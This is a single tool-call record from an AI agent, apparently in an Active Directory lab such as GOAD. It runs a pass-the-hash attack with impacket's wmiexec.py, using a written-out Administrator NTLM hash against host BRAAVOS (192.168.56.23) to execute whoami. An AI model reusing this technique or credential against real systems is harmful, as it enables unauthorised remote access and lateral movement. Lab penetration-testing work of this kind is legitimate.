# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 BRAAVOS 本地 Administrator 哈希执行 whoami 取证","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cd /tmp/goad \u0026\u0026 H=aad3b435b51404eeaad3b435b51404ee:1a72719ac5ae3413b92cbddf2cad63b6; echo '=== wmiexec hash Administrator@BRAAVOS whoami ==='; timeout 90 python3 ~/.local/bin/wmiexec.py -hashes $H Administrator@192.168.56.23 'whoami' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -4; echo '=== whoami /user ==='; timeout 90 python3 ~/.local/bin/wmiexec.py -hashes $H Administrator@192.168.56.23 'whoami /user' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -8","timeout":240},"identifier":"braavos_admin_hash_whoami"}
```

